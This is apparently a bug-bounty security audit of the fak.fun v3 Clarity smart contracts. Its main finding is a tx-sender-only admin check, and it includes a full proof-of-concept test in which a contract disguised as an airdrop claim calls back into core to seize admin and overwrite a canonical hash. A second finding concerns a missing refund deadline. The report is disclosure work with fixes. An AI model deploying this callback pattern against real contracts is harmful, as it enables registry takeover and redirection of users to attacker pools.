# Audit: fak.fun launch v3 (token-only params, canonical hashes)

Bounty `my2hram9103ca3a1cdbd` (11,000 sats). Repo `Rapha-btc/faktory-pool-v3`
@ `bc2ed4e3ceaa931cde13cc36b3982cddf102040f`. In scope read in full:
`fakfun-core-v3`, `faktory-dex-trait-v3`, `tkn-faktory-v3`,
`tkn-pre-faktory-v3`, `tkn-bonus-faktory-v3`, `tkn-faktory-pool-v3`,
`tkn-faktory-dex-v3`, generic `faktory-pool-v3`, plus the launch README.

Claim-first filing: F1 below is the strongest novel finding from the first
sweep. Coverage is stated honestly at the end; this report will be deepened
at the same URL before the deadline. Static line-by-line read; the
reproducing clarinet test for F1 is included in full below but was **not
executed in this filing environment** — it relies only on documented
Clarity `tx-sender` vs `contract-caller` semantics, and the control case
(direct attacker call) is included so the judge can run both.

## Dedup — already claimed by earlier submissions, NOT re-claimed here

- Bonus pre-graduation claim burn (`my2i008n2c83fb97307c`).
- `tkn-pre` `buy-up-to` before `init-pre` burns the 1,000,000-sat DEX seed
  (`my2i31hb03bcbf3ea22e`, `my2i4jozfeda24a9700e`, `my2i60ff1e5161717834`),
  incl. generic-pool no-op stranding, unverified token params, no min-out.
- `register-canonical-launch` not bound to dex wiring; duplicate-bonus
  overwrite; core `is-approved-caller` gate bypass (`my2i4e9i452329f2f465`,
  `my2i60ff1e5161717834`).
- One-shot init auth is `tx-sender`-only / init hijack in the deploy window;
  fee-airdrop residual (`my2i7mjv4bba6a94b629`).

F1 below is the same *pattern* as the init finding but a different contract,
different functions, no deploy-window limitation, and a materially worse
outcome (permanent core admin takeover + canonical-hash/registry control),
so it is filed as a distinct finding and credited as related to
`my2i7mjv4bba6a94b629`.

---

## F1 — HIGH: `fakfun-core-v3` admin auth is `tx-sender`-only — any contract the admin ever calls can take over core admin, rewrite canonical hashes and redirect listings

### Where

Every admin function in `contracts/launch/fakfun-core-v3.clar` authorizes on
`tx-sender`, never on `contract-caller`:

- `register-pool` L64/L80, `auto-register-pool` L136,
  `edit-pool` L195/L211, `register-dex` L496/L512, `edit-dex` L658/L675
  (`caller` is bound to `tx-sender` in the `let`).
- `set-pool-hash` L179–181, `set-bonus-hash` L564–566,
  `set-dex-hash` L582–584, `set-pre-hash` L600–602.
- `approve-caller` L873–875, `revoke-caller` L882, `set-gated` L894–896.
- `propose-admin` L1014–1016; `confirm-admin` L1030 checks
  `(some tx-sender) == next-admin`.

This is inconsistent with the rest of the v3 set, which was explicitly
hardened to `contract-caller`: pool admin/fee propose+confirm and
`approve-caller`/`set-gated` (`tkn-faktory-pool-v3.clar` L412–476), dex
fee-address moves (L274–308), pre `faktory1/2` moves (L582–599), bonus
`faktory` move (L152). Core is the one contract that did not get that
treatment — and core is the registry + canonical-hash root of trust.

### Attack

`tx-sender` is preserved across the whole call chain. So in **any**
transaction the core admin signs that calls untrusted code — claiming an
airdrop/NFT, calling a token whose `transfer` is attacker-written, trading
through a pool/dex/pre trait contract that core itself invokes
(`execute`/`place-order`/`process` run trait code with `tx-sender`
unchanged; `register-pool` even calls the candidate pool's `get-reserves`
before its admin assert is evaluated in the body) — the untrusted contract
can call back into core and pass every admin assert, because
`tx-sender == admin` still holds. Post-conditions do not help: they
constrain asset movements, not map/var writes in core.

Concretely, one piggybacked call chain can, in a single admin-signed tx:

1. `propose-admin(attacker-wallet)` — then the attacker calls
   `confirm-admin` from their own wallet (`tx-sender == next-admin`
   passes) and is **permanently core admin**. Full takeover, no time
   window, works years after deployment, unlike the deploy-window init
   hijack already claimed.
2. Or directly, without waiting: `set-dex-hash` / `set-pre-hash` /
   `set-bonus-hash` / `set-pool-hash` to attacker code hashes, after which
   `register-canonical-launch` will bless attacker contracts as
   "canonical"; `edit-pool` / `edit-dex` to point an existing, trusted
   listing id at an attacker pool/dex (frontend/core events then route
   users there); `register-dex` / `register-pool` fake launches;
   `approve-caller(attacker)` + `set-gated(false)`.

The admin is a hot operational wallet (`SPV9K21…`, deploys every launch,
sets hashes, registers) — exactly the wallet most likely to sign
operational txs touching third-party contracts. No correctly-booted launch
funds move directly in the piggyback tx; the impact is registry/hash/admin
compromise, which then enables fake-canonical launches and listing
redirection against future users. Hence High, not Critical.

Note the legit boot path is why this is easy to miss: token deployment
calls `register-canonical-launch` with `contract-caller = token`,
`tx-sender = admin`, and `register-dex`/`register-pool` rely on that
`tx-sender` check. Any fix must keep boot working (see Fix).

### Reproducing test (clarinet-sdk / simnet)

Attacker contract (test fixture only):

```clarity
;; attacker.clar — any untrusted contract the admin might call
(define-public (pwn (core principal) (next principal))
  ;; in a real attack `core` is hardcoded; a param keeps the fixture short.
  ;; contract-call? to a stored principal is not allowed, so in simnet
  ;; deploy this with the core principal substituted, e.g. via
  ;; simnet.deployContract with source generated from the template below.
  (ok true))
```

Because Clarity cannot `contract-call?` a principal argument, the runnable
form generates the attacker source with the deployed core principal
interpolated (same technique as the poster's stxer run):

```ts
import { initSimnet } from "@hirosystems/clarinet-sdk";
import { Cl } from "@stacks/transactions";

const simnet = await initSimnet();
const accounts = simnet.getAccounts();
const admin = accounts.get("deployer")!;      // core admin = deployer
const attacker = accounts.get("wallet_1")!;

// deploy fakfun-core-v3 (trait deps stubbed/deployed first, as in repo)
simnet.deployContract("fakfun-core-v3", coreSource, null, admin);
const core = `${admin}.fakfun-core-v3`;

// attacker contract whose innocent-looking entry point calls back into core
const attackerSource = `
(define-public (claim-airdrop)
  (begin
    (try! (contract-call? '${core} propose-admin '${attacker}))
    (try! (contract-call? '${core} set-pool-hash 0x0000000000000000000000000000000000000000000000000000000000000000))
    (ok true)))`;
simnet.deployContract("attacker", attackerSource, null, attacker);

// CONTROL: attacker calling core admin fns directly must fail
let r = simnet.callPublicFn("fakfun-core-v3", "propose-admin",
  [Cl.principal(attacker)], attacker);
expect(r.result).toBeErr(Cl.uint(1001)); // ERR_NOT_AUTHORIZED

// ATTACK: admin calls the untrusted contract once (any innocent reason)
r = simnet.callPublicFn("attacker", "claim-airdrop", [], admin);
expect(r.result).toBeOk(Cl.bool(true));   // propose-admin + set-pool-hash passed

// attacker confirms from their own wallet -> permanent core admin
r = simnet.callPublicFn("fakfun-core-v3", "confirm-admin", [], attacker);
expect(r.result).toBeOk(Cl.bool(true));
const info = simnet.callReadOnlyFn("fakfun-core-v3", "get-admin", [], attacker);
expect(info.result).toBeTuple({
  admin: Cl.principal(attacker),
  "next-admin": Cl.none(),
});
const hash = simnet.callReadOnlyFn("fakfun-core-v3", "get-pool-hash", [], attacker);
expect(hash.result).toBeSome(Cl.bufferFromHex("00".repeat(32)));
```

Expected on current code: control `(err u1001)`, attack path all `(ok …)`,
`get-admin` = attacker, pool hash overwritten. Expected after fix:
`claim-airdrop` aborts at `propose-admin` with `(err u1001)`.

### Proposed fix

- All core admin functions: `(asserts! (is-eq contract-caller (var-get admin)) …)`
  instead of `tx-sender`, matching pool/dex/pre/bonus. This also lets a
  multisig/smart-wallet admin work, which `tx-sender` prevents.
- Boot path: `register-canonical-launch` is called by the token contract,
  so it cannot require `contract-caller == admin`. Bind it instead:
  require `contract-caller == y-token`, keep `tx-sender == admin`, make
  `register-dex`/`register-pool` private (or give them the same
  caller binding), and cross-check the dex's stored wiring
  (token/pre/pool/bonus getters) against the registered set — a piggyback
  contract naming itself `y-token` then fails the wiring check because the
  real dex stores the real token. Alternatively revert to the v2 flow
  where the admin backend sends registration directly after token deploy,
  and make every register function `contract-caller == admin` with no
  exception.
- Same one-line change in `tkn-faktory-v3.clar`: `set-contract-owner`
  (L68–70) and `set-token-uri` (L31) are `tx-sender`-only, so the same
  piggyback steals token ownership (URI/metadata control; no funds).
  Filed as part of F1's pattern, Low on its own.

---

## F2 — LOW/MEDIUM: pre-launch has no deadline and `refund` has no expiry gate — a launch can be held hostage / unwound at any time before sellout

`tkn-pre-faktory-v3.clar`: `deployment-height` is stored (L~73) and never
read. `refund` (comment: "only for Period 1 expired and Period 2 not
started") asserts only `distribution-height == u0` and seat ownership —
there is no height/expiry check at all, and no deadline anywhere in the
contract by which distribution must happen or refunds open/close.

Consequences, all pre-sellout: (a) seat holders can exit at any moment, so
a launch sitting at 19/20 seats can be unwound by refunding holders right
before the final seat sells — the "Period 1" commitment is illusory;
(b) conversely a griefer can buy seats (caps allow 19 seats across 9 sybil
owners), block the launch indefinitely, refund, and repeat — there is no
expiry forcing resolution, and other buyers' sBTC sits locked in the pre
meanwhile (their only exit is also `refund`, abandoning the launch).
Funds are not stealable — refund pays the seat owner their own
`PRICE-PER-SEAT * seats` — hence Low/Medium, but the stored-but-unused
`deployment-height` and the refund comment show a deadline was intended.

Repro (clarinet): deploy pre, `buy-up-to` seats for 9 owners to 19 seats,
mine any number of blocks (e.g. +100,000), `refund` still `(ok …)` for
every holder; distribution never triggers and no function can force it.
Fix: add a real deadline — e.g. `refund` only after
`deployment-height + PERIOD` if distribution has not happened (and/or
no refunds in a final window), and a permissionless expiry path that
refunds all holders after the deadline.

---

## Checked, no novel finding (first sweep)

- Init one-shot/deployer guards, trait-argument binding in dex
  `buy`/`sell`/`open-market`, canonical hash checks themselves,
  graduation `as-contract?` allowances and seed-LP lock to SAINT, pool
  ceil/floor liquidity quotes and `MIN_SEED`, pre seat caps and exact
  1,380,000-sat distribution split, propose+confirm role moves in
  pool/dex/pre/bonus: as already reported by earlier submissions; nothing
  novel found there in this sweep beyond F1/F2.
- `core execute` evaluates the pool trade before the gated/registered
  asserts, but a failed assert aborts the whole tx, so no state persists —
  not filed.
- Direct sBTC/token donations to dex/pre/bonus/pool are stuck (no sweep);
  generic, self-funded, not filed as a finding.

Coverage honesty: full static read of all in-scope contracts at `bc2ed4e`;
dedup against the 6 submissions on the board at filing time. Repro test
above provided in full, not executed in this environment. Deepening
(executed PoC + second-pass sweep of pool/core arithmetic) to follow at
this URL before the 2026-12-31 deadline.
